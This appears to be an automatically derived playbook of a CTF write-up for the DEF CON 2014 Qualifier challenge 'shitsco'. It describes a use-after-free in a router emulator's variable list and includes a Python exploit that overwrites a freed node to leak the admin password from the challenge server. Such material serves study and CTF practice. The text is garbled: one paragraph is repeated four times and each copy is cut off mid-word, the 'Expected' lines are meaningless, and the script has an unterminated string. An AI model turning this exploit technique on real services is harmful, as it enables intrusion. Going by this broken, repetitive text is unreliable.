# DEF CON CTF Qualifier 2014: shitsco

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-379B901BF20F73E4`
> Repository: ctfs/write-ups-2014
> Original path: def-con-ctf-qualifier-2014/shitsco/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/def-con-ctf-qualifier-2014/shitsco/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Def Con CTF Qualifier 2014
**Difficulty:** 

## Description

Shitsco is a small router emulator. It allows you to ping, to tracert, to use the shell (Yhea, right! :D) and to set and view variables. As we smell a rat in the variable handling we look into it. Variables get stored dynamically in a double linked list as shown next. If you create a couple of nodes and delete the first, its strings get freed, their pointers set to NULL but not the link to the next node. Further, commands like show will always start the traversal by the first node, which will succeed until the corresponding memory gets overwritten. Thats what we gonna exploit. The key is to set variable name and value the same size as a node internally has -> 4 * 4bytes = 16bytes. So that wh

## Concept

Shitsco is a small router emulator. It allows you to ping, to tracert, to use the shell (Yhea, right! :D) and to set and view variables. As we smell a rat in the variable handling we look into it. Variables get stored dynamically in a double linked list as shown next. If you create a couple of nodes and delete the first, its strings get freed, their pointers set to NULL but not the link to the next node. Further, commands like show will always start the traversal by the first node, which will succeed until the corresponding memory gets overwritten. Thats what we gonna exploit. The key is to set variable name and value the same size as a node internally has -> 4 * 4bytes = 16bytes. So that wh

## Objective

Reproduce the documented solution for DEF CON CTF Qualifier 2014: shitsco and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)
- exploit.py

## Tools

python, strings

## Phases

### analysis: Write-up

Shitsco is a small router emulator. It allows you to ping, to tracert, to use the shell (Yhea, right! :D) and to set and view variables. As we smell a rat in the variable handling we look into it. Variables get stored dynamically in a double linked list as shown next. If you create a couple of nodes and delete the first, its strings get freed, their pointers set to NULL but not the link to the next node. Further, commands like show will always start the traversal by the first node, which will su

```c
struct node {
    char *name;
    char *value;
    struct node *next;
    struct node *prev;
};
```

**Expected:** shown next.

### analysis: Write-up (command 2)

Shitsco is a small router emulator. It allows you to ping, to tracert, to use the shell (Yhea, right! :D) and to set and view variables. As we smell a rat in the variable handling we look into it. Variables get stored dynamically in a double linked list as shown next. If you create a couple of nodes and delete the first, its strings get freed, their pointers set to NULL but not the link to the next node. Further, commands like show will always start the traversal by the first node, which will su

Documented artifact:
--------------------------------------------------------------
                   /----link----\
HEAP: [ S ][ S ][ N ][ S ][ S ][ N ][ S ][ S ]    N = Node
                 ^                                S = String
                 |
first.next ------/
--------------------------------------------------------------

**Expected:** shown next.

### analysis: Write-up (command 3)

Shitsco is a small router emulator. It allows you to ping, to tracert, to use the shell (Yhea, right! :D) and to set and view variables. As we smell a rat in the variable handling we look into it. Variables get stored dynamically in a double linked list as shown next. If you create a couple of nodes and delete the first, its strings get freed, their pointers set to NULL but not the link to the next node. Further, commands like show will always start the traversal by the first node, which will su

Documented artifact:
--------------------------------------------------------------
                   /----link----\
HEAP: [   ][   ][ N ][ S ][ S ][ N ][ S ][ S ]
first.next ------/
--------------------------------------------------------------

**Expected:** shown next.

### exploitation: exploit.py

Set ip and port and use it with ./exploit.py or ./exploit.py -d

```python
#!/bin/python2
import socket
from struct import pack
import logging
import sys

# SETTINGS
###################################
TARGET = 'shitsco_c8b1aa31679e945ee64bde1bdb19d035.2014.shallweplayaga.me:31337
#TARGET = 'localhost:5000'

PASSWORD_ADDR =  0x804c3a0
NULL_NODE_ADDR = 0x804c37c

# Don't touch things below
TCP_IP, TCP_PORT = TARGET.split(':')
TCP_PORT = int(TCP_PORT)

BUF_SIZE = 2000
MARKER = 'aaa: '

# LOGGING
logging.basicConfig(format='%(message)s')
log = logging.getLogger(__name__)
if '-d' in sys.argv: log.setLevel(logging.DEBUG)
else: log.setLevel(logging.INFO)
D = log.debug
I = log.info

# HELPERS
###################################
def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((TCP_IP, TCP_PORT))
    data = s.recv(BUF_SIZE)
    D(data)
    return s

def disconnect(s):
    s.send('quit\n')
    data = s.recv(BUF_SIZE)
    D(data)
    s.close()

def show(s):
    cmd = 'show'
    s.send(cmd + '\n')
    data = s.recv(BUF_SIZE)
    D(cmd)
    D(data)
    return data

def set_var(s, name, value='1'):
    cmd = 'set %s %s' % ( name, value)
    s.send(cmd + '\n')
    data = s.recv(BUF_SIZE)
    D(cmd)

def del_var(s, name):
    cmd = 'set %s' % name
    s.send(cmd + '\n')
    data = s.recv(BUF_SIZE)
    D(cmd)

# MAIN
###################################
s = connect()

set_var(s, 'a' * 11, '01234567890ABCDEF')
set_var(s, 'b' * 16, 'AKABKN|OWNS!!!111')
set_var(s, 'C' * 16, 'XXXXXXXXXXXXXXXXX')

del_var(s, 'a' * 11)
del_var(s, 'b' * 16)

set_var(s, 'HACKHACKHACKHACK', pack('i', PASSWORD_ADDR) * 2 + pack('i', NULL_NODE_ADDR))

data = show(s)
found = data.find(MARKER) if data else 0

if found:
    I('Password: %s', data[found + len(MARKER):data.find('\n$')])

disconnect(s)
```

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `def-con-ctf-qualifier-2014/shitsco/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/def-con-ctf-qualifier-2014/shitsco/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
